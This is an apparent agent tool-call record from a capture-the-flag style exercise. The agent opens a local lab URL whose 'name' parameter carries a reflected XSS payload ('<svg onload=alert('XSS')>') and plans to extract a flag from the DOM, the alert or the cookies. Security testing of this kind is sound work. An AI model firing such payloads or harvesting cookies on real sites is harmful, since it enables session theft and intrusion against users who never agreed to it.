# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, open XSS URL in go-rod browser and extract flag from DOM/alert/cookies","directly_call_identifier":"browser_xss_flag_final","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":15,"url":"http://127.0.0.1:32806/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E"},"next_movements":[{"id":"headless_xss_flag_extract","op":"doing"}]}
```

